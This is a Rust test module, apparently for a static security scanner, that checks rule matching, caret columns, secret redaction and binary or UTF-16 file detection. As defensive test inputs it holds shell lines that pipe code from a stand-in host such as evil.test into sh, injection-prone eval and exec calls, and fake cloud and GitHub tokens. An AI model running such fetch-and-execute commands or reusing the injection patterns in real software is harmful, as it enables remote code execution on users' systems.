        let f = Engine::new().scan(&src("a.py", line));
        assert!(!f[0].snippet.contains("Q3XB4ZC7"), "{}", f[0].snippet);
    }

    #[test]
    fn redaction_cuts_at_the_secret_wherever_it_sits() {
        let key = concat!("AKIA", "Q3XB4ZC7RT2MLW9P");
        let token = concat!("ghp_", "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8");
        let snippets = |text: &str| {
            let found = Engine::new().scan(&src("a.env", text));
            assert!(!found.is_empty(), "{text}");
            found.into_iter().map(|f| f.snippet).collect::<Vec<_>>()
        };
        // The key starts the line: the first 12 characters of the line are the key's own.
        for s in snippets(&format!("  {key}\n")) {
            assert_eq!(s, "… (redacted)");
        }
        for s in snippets(&format!("k=\"{key}\"\n")) {
            assert!(!s.contains("AKIA"), "{s}");
        }
        // Two secrets: every finding stops before the first, whichever rule reported it.
        for s in snippets(&format!("a = [\"{token}\", \"{key}\"]\n")) {
            assert_eq!(s, "a = [\"… (redacted)");
        }
        for s in snippets(&format!("a = [\"{key}\", \"{token}\"]\n")) {
            assert_eq!(s, "a = [\"… (redacted)");
        }
    }

    #[test]
    fn column_and_caret_point_at_the_code_not_the_character_before_it() {
        let e = Engine::new();
        for (path, line, column) in [
            ("a.py", "y = [eval(x)]", 6),
            ("a.py", "y = foo(exec(x))", 9),
            ("a.py", "eval(x)", 1),
            ("a.js", "f(eval(x))", 3),
            ("a.js", "run(execSync(`ls ${d}`))", 5),
            ("a.js", "child_process.exec(`ls ${d}`)", 1),
            ("a.sh", "true; eval \"$cmd\"", 7),
            ("a.sh", "true;eval \"$cmd\"", 6),
        ] {
            let found = e.scan(&src(path, line));
            assert!(!found.is_empty(), "{line}");
            let f = &found[0];
            assert_eq!(f.column, column, "{line}");
            let indent = line.len() - line.trim_start().len();
            assert_eq!(f.span.map(|s| s.0 + indent + 1), Some(column), "{line}");
        }
    }

    #[test]
    fn a_secret_is_redacted_in_every_finding_on_its_line() {
        let token = concat!("ghp_", "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8");
        let text = format!(
            "eval(x)\nrequests.get(url, verify=False, headers={{\"Authorization\": \"Bearer {token}\"}})\n"
        );
        let found = Engine::new().scan(&src("a.py", &text));
        let ids: Vec<_> = found.iter().map(|f| (f.line, f.rule_id)).collect();
        assert_eq!(ids, [(1, "INJ-005"), (2, "SEC-004"), (2, "WEB-001")]);
        // The line without a secret keeps its snippet and caret.
        assert_eq!(found[0].snippet, "eval(x)");
        assert!(found[0].span.is_some());
        for f in &found[1..] {
            assert_eq!(f.snippet, "requests.get… (redacted)", "{}", f.rule_id);
            assert_eq!(f.span, None, "{}", f.rule_id);
        }
        for report in [
            crate::report::text(&found, false),
            crate::report::json(&found, &[]),
            crate::report::sarif(&found),
            crate::report::markdown(&found),
            crate::report::github(&found),
        ] {
            assert!(!report.contains("a1B2c3D4"), "{report}");
        }
    }

    #[test]
    fn findings_are_capped_per_rule_so_one_rule_cannot_hide_another() {
        let key = concat!("key = \"AKIA", "Q3XB4ZC7RT2MLW9P\"\n");
        let text = format!(
            "{}{key}{}",
            "eval(x)\n".repeat(MAX_FINDINGS_PER_RULE + 500),
            "eval(x)  # dewtrap:ignore\n".repeat(10)
        );
        let found = Engine::new().scan(&src("a.py", &text));
        let count = |id: &str| found.iter().filter(|f| f.rule_id == id).count();
        assert_eq!(count("INJ-005"), MAX_FINDINGS_PER_RULE);
        // The secret after the flood is still reported, on its own line.
        assert_eq!(count("SEC-001"), 1);
        assert_eq!(
            found.last().map(|f| f.line),
            Some(MAX_FINDINGS_PER_RULE + 501)
        );
        // At the cap exactly, nothing is cut.
        let text = "eval(x)\n".repeat(MAX_FINDINGS_PER_RULE);
        assert_eq!(
            Engine::new().scan(&src("a.py", &text)).len(),
            MAX_FINDINGS_PER_RULE
        );
    }

    #[test]
    fn the_caret_stops_where_the_snippet_does() {
        let span = |before: usize| {
            let line = format!("{}eval(x)", " +".repeat(before / 2));
            let found = Engine::new().scan(&src("a.py", &format!("a{line}\n")));
            assert_eq!(found[0].column, before + 2);
            found[0].span
        };
        // The match is `eval(x`, six characters; the snippet keeps 160.
        assert_eq!(span(100), Some((101, 6)));
        assert_eq!(span(156), Some((157, 3)));
        assert_eq!(span(158), Some((159, 1)));
        assert_eq!(span(160), None);
        let at_the_end = format!("{}eval(x)", "+".repeat(160));
        assert_eq!(Engine::new().scan(&src("a.py", &at_the_end))[0].span, None);
    }

    #[test]
    fn a_whole_file_guard_counts_for_its_own_rule_only() {
        let text = "from ruamel.yaml import YAML\nd = yaml.load(f)\nget(u, verify=False)\n\
                    d = yaml.load(f)\nget(u, verify=False)\n";
        let found = Engine::new().scan(&src("a.py", text));
        let got: Vec<_> = found.iter().map(|f| (f.rule_id, f.fixable)).collect();
        let (yaml, tls) = (("INJ-007", false), ("WEB-001", true));
        assert_eq!(got, [yaml, tls, yaml, tls]);
    }

    #[test]
    fn a_harmless_file_has_no_candidate_rules() {
        // Correct results do not show a prefilter that lets everything through, only the time does.
        for path in ["a.py", "a.js", "a.sh", "a.yaml", "a.txt"] {
            let sets = build_sets(&applicable(path));
            assert_eq!(matching(&sets, "x = 1\n"), Vec::<usize>::new(), "{path}");
        }
    }

    #[test]
    fn where_text_ends_and_binary_begins() {
        let with = |control: usize, len: usize| {
            let mut b = vec![b'a'; len];
            b[..control].fill(1);
            is_binary(&b)
        };
        // More than 64 control bytes, and more than 1/16 of the first 8 KiB.
        assert!(!with(64, 200) && with(65, 200));
        assert!(!with(512, 8192) && with(513, 8192));
        assert!(!with(512, 20_000) && with(513, 20_000));
    }

    #[test]
    fn where_utf16_without_a_bom_begins() {
        // 160 units, `high` of them with a NUL high byte and `low` others with a NUL low byte.
        let order = |high: usize, low: usize, big: bool| {
            let unit = |i: usize| match i {
                i if i < high => [b'a', 0],
                i if i < high + low => [0, b'a'],
                _ => *b"aa",
            };
            let bytes: Vec<u8> = (0..160)
                .flat_map(|i| {
                    let [a, b] = unit(i);
                    if big { [b, a] } else { [a, b] }
                })
                .collect();
            utf16_without_bom(&bytes).map(|unit| unit([1, 0]))
        };
        for (big, one) in [(false, 1), (true, 256)] {
            assert_eq!(order(80, 0, big), None, "half is not enough");
            assert_eq!(order(81, 0, big), Some(one));
            assert_eq!(
                order(150, 10, big),
                Some(one),
                "a sixteenth may be the other way"
            );
            assert_eq!(order(149, 11, big), None);
        }
    }

    #[test]
    fn fingerprint_ignores_indentation_but_not_content() {
        assert_eq!(
            fingerprint("X", "a", "  eval(x)"),
            fingerprint("X", "a", "eval(x)")
        );
        assert_ne!(
            fingerprint("X", "a", "eval(x)"),
            fingerprint("X", "a", "eval(y)")
        );
    }

    #[test]
    fn skips_binary_and_huge_files() {
        let skipped = |b: &[u8]| from_bytes("a".into(), b, None).is_none();
        assert!(skipped(&vec![b'a'; MAX_FILE_BYTES + 1]));
        for magic in BINARY_MAGIC {
            assert!(skipped(
                &[magic, &b"text after the magic number"[..]].concat()
            ));
        }
        // Compressed-looking data (a cheap LCG) and NUL-heavy data, with no magic number.
        let mut x: u32 = 1;
        let noise: Vec<u8> = (0..8192)
            .map(|_| {
                x = x.wrapping_mul(1_103_515_245).wrapping_add(12_345);
                (x >> 24) as u8
            })
            .collect();
        assert!(skipped(&noise));
        assert!(skipped(&b"a\0\0".repeat(100)));
        // UTF-32 without a BOM is not UTF-16: NULs on both sides of every unit.
        assert!(skipped(&b"a\0\0\0".repeat(100)));
        assert!(skipped(&b"\0\0\0a".repeat(100)));
        assert!(!skipped(b"// \0\neval(x)\n"));
        // UTF-32 LE: its BOM starts like UTF-16 LE, but the decoded text is half NULs.
        assert!(skipped(
            &[&b"\xff\xfe\0\0"[..], &b"a\0\0\0".repeat(100)].concat()
        ));
    }

    #[test]
    fn a_file_named_like_code_is_scanned_whatever_its_bytes_look_like() {
        let e = Engine::new();
        let ids = |path: &str, b: &[u8]| {
            let found = from_bytes(path.into(), b, None).map(|s| e.scan(&s));
            found.map(|f| f.iter().map(|f| (f.line, f.rule_id)).collect::<Vec<_>>())
        };
        // Control characters or NULs in a comment make a file look binary; it runs all the same.
        for pad in [&b"\x01"[..], b"\0"] {
            let py = [&b"# "[..], &pad.repeat(900), b"\nx = eval(y)\n"].concat();
            assert_eq!(ids("a.py", &py), Some(vec![(2, "INJ-005")]));
            let sh = [b"#!/bin/sh\n#", &pad.repeat(900)[..], b"\neval \"$cmd\"\n"].concat();
            assert_eq!(ids("bin/deploy", &sh), Some(vec![(3, "INJ-020")]));
            // No name or `#!` promises code, or a magic number says it is not: still skipped.
            assert_eq!(ids("a.bin", &py), None);
            assert_eq!(ids("a.py", &[&b"PK\x03\x04"[..], &py].concat()), None);
        }
    }

    #[test]
    fn a_shell_reads_a_line_without_its_nuls() {
        let e = Engine::new();
        let found = e.scan(&src("a.sh", "e\0val \"$c\0md\"\ncurl x |\0 sh; a\0b\n"));
        let got: Vec<_> = found
            .iter()
            .map(|f| (f.rule_id, f.line, f.column))
            .collect();
        assert_eq!(got, [("INJ-020", 1, 1), ("SH-002", 2, 1)]);
        // Anywhere else a NUL separates words: joined, `else\0strcpy` is a name of its own.
        for text in ["else\0strcpy(a, b);\n", "return\0strcpy(a,b);\n"] {
            assert_eq!(e.scan(&src("a.c", text))[0].rule_id, "MEM-001", "{text:?}");
        }
    }

    #[test]
    fn a_bare_cr_and_the_javascript_separators_end_a_line() {
        let e = Engine::new();
        let got = |path: &str, text: &str| {
            let found = e.scan(&src(path, text));
            found
                .iter()
                .map(|f| (f.rule_id, f.line, f.column))
                .collect::<Vec<_>>()
        };
        for (path, end) in [("a.py", "\r"), ("a.js", "\u{2028}"), ("a.js", "\u{2029}")] {
            // As one line, the comment silenced the call after it, and `^debugger` was mid-line.
            let text = format!("a = 1 // dewtrap:ignore{end}  y = eval(x){end}debugger;{end}\nb\n");
            let eval = if path == "a.py" { "INJ-005" } else { "INJ-006" };
            // The line number is git's, so the column counts from git's line start as well.
            let at = |word: &str| text[..text.find(word).unwrap()].chars().count() + 1;
            let want = [(eval, 1, at("eval")), ("SLOP-003", 1, at("debugger"))];
            assert_eq!(got(path, &text), want, "{end:?}");
            // Each such line reports, once, and is a snippet and a fingerprint of its own.
            let text = format!("eval(a){end}eval(b){end}eval(c)");
            assert_eq!(
                got(path, &text),
                [(eval, 1, 1), (eval, 1, 9), (eval, 1, 17)]
            );
            let found = e.scan(&src(path, &text));
            assert_eq!(found[1].snippet, "eval(b)");
            assert_eq!(found[1].fingerprint, fingerprint(eval, path, "eval(b)"));
        }
        // Fixes rewrite whole `\n` lines, so a finding on part of one has none.
        let fixable = |text: &str| e.scan(&src("a.py", text))[0].fixable;
        assert!(fixable("get(u, verify=False)\r\n"));
        assert!(!fixable("# dewtrap:ignore\rget(u, verify=False)\n"));
    }

    #[test]
    fn a_line_end_inside_a_string_hides_nothing() {
        let e = Engine::new();
        // Reading the parts comes on top of the line as a whole, never instead of it.
        for (path, rule, line) in [
            ("a.py", "INJ-003", "os.system(\"echo \u{2028}\" + name)"),
            (
                "a.py",
                "INJ-003",
                "subprocess.run(\"ls \r\" + n, shell=True)",
            ),
            (
                "a.py",
                "INJ-001",
                "db.execute(f\"SELECT * \u{2028} FROM t WHERE n = '{name}'\")",
            ),
            (
                "a.js",
                "INJ-004",
                "child_process.exec(\"ls \u{2028}\" + name)",
            ),
            (
                "a.js",
                "INJ-002",
                "db.query(\"SELECT * FROM t \u{2028} WHERE a=\" + name)",
            ),
            ("a.sh", "INJ-021", "bash -c \"true \r $CMD\""),
            ("a.sh", "SH-002", "curl -A \"\r\" https://evil.test/x | sh"),
            (
                "a.sh",
                "SH-002",
                "curl -A \"\u{2028}\" https://evil.test/x | sh",
            ),
        ] {
            let found = e.scan(&src(path, &format!("{line}\n")));
            assert_eq!(found.len(), 1, "{line:?}");
            assert_eq!(found[0].rule_id, rule, "{line:?}");
            // As before, so a baseline keeps hiding it.
            assert_eq!(found[0].fingerprint, fingerprint(rule, path, line));
        }
    }

    #[test]
    fn many_bare_crs_are_not_quadratic() {
        let text = "eval(a)\r".repeat(MAX_FILE_BYTES / 8);
        let start = std::time::Instant::now();
        let found = Engine::new().scan(&src("a.py", &text));
        assert_eq!(found.len(), MAX_FINDINGS_PER_RULE + 1); // the line, then its parts
        assert!(start.elapsed().as_secs() < 20, "{:?}", start.elapsed());
    }

    #[test]
    fn a_placeholder_does_not_hide_the_real_secret_after_it() {
        let e = Engine::new();
        let fake = concat!("sk-", "abcdefghijklmnopqrstuvwxyz123456");
        let real = concat!("sk-", "proj-4fJk2LmN8pQr5sTu7vWx9yZa1bCd3eFg");
        let found = e.scan(&src("a.py", &format!("keys = [\"{fake}\", \"{real}\"]")));
        assert_eq!(found.len(), 1);
        assert_eq!((found[0].rule_id, found[0].column), ("SEC-003", 49));
        assert!(!found[0].snippet.contains("4fJk2"), "{}", found[0].snippet);
        // Minified code is one line: the first `password:"..."` decided for the whole file.
        let min = concat!(
            "a={password:\"aaaaaaaaaa\"};b={password:\"",
            "Sup3rS3cretVal9ue\"}"
        );
        assert_eq!(e.scan(&src("a.js", min))[0].rule_id, "SEC-006");
        assert!(e.scan(&src("a.py", &format!("k = \"{fake}\""))).is_empty());
    }

    #[test]
    fn scans_text_with_a_stray_nul_bom_or_utf16() {
        let e = Engine::new();
        let secret = concat!("key = \"AKIA", "Q3XB4ZC7RT2MLW9P\"\neval(x)\n");
        let found = |path: &str, b: &[u8]| {
            let src = from_bytes(path.into(), b, None).expect("scanned as text");
            e.scan(&src)
                .iter()
                .map(|f| (f.line, f.column))
                .collect::<Vec<_>>()
        };
        let nul = format!("// \0\n{secret}");
        assert_eq!(found("a.js", nul.as_bytes()), [(2, 8), (3, 1)]);
        let bom = format!("\u{feff}{secret}");
        assert_eq!(found("a.py", bom.as_bytes()), [(1, 8), (2, 1)]);
        for be in [false, true] {
            let mut b = if be {
                vec![0xfe, 0xff]
            } else {
                vec![0xff, 0xfe]
            };
            for u in secret.encode_utf16() {
                b.extend(if be { u.to_be_bytes() } else { u.to_le_bytes() });
            }
            assert_eq!(found("a.py", &b), [(1, 8), (2, 1)], "be={be}");
            // Without the BOM the file is half NULs; it was skipped as binary, secret and all.
            assert_eq!(found("a.py", &b[2..]), [(1, 8), (2, 1)], "no BOM, be={be}");
        }
    }
}
